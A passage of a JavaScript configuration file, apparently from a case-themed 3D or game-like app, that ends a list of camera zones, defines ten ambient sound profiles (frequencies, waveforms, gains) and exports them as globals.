      { label: 'LEFT ATC DESK', pos: [-1.4, 2.05, 2.35], target: [-1.35, 0.82, -0.15] },
      { label: 'RIGHT AVIONICS', pos: [1.3, 2.15, 2.55], target: [2.0, 1.0, -0.45] }
    ]
  };

  const CASE_AMBIENCE_PROFILES = {
    1: { label: 'Office AC Hum', baseFreq: 68, wave: 'sine', gain: 0.025, pulseType: 'office' },
    2: { label: 'Hotel HVAC Hum', baseFreq: 62, wave: 'sine', gain: 0.022, pulseType: 'hotel' },
    3: { label: 'SOC Server Fans', baseFreq: 112, wave: 'sawtooth', gain: 0.018, pulseType: 'server' },
    4: { label: 'Workshop Fluorescent', baseFreq: 120, wave: 'triangle', gain: 0.020, pulseType: 'workshop' },
    5: { label: 'Night Rooftop Wind', baseFreq: 95, wave: 'sine', gain: 0.022, pulseType: 'wind' },
    6: { label: 'Studio GPU Whir', baseFreq: 104, wave: 'triangle', gain: 0.018, pulseType: 'server' },
    7: { label: 'Harbor Fog & Waves', baseFreq: 56, wave: 'sine', gain: 0.024, pulseType: 'port' },
    8: { label: 'Vault Sub-Bass Hum', baseFreq: 52, wave: 'sine', gain: 0.025, pulseType: 'vault' },
    9: { label: 'ICU Monitor Pulse', baseFreq: 65, wave: 'sine', gain: 0.016, pulseType: 'icu' },
    10: { label: 'ATC VHF Carrier', baseFreq: 86, wave: 'sine', gain: 0.018, pulseType: 'atc' }
  };

  root.ARTIFACT_TELEMETRY = ARTIFACT_TELEMETRY;
  root.CASE_CAMERA_ZONES = CASE_CAMERA_ZONES;
  root.CASE_AMBIENCE_PROFILES = CASE_AMBIENCE_PROFILES;
})(typeof window !== 'undefined' ? window : (typeof global !== 'undefined' ? global : this));
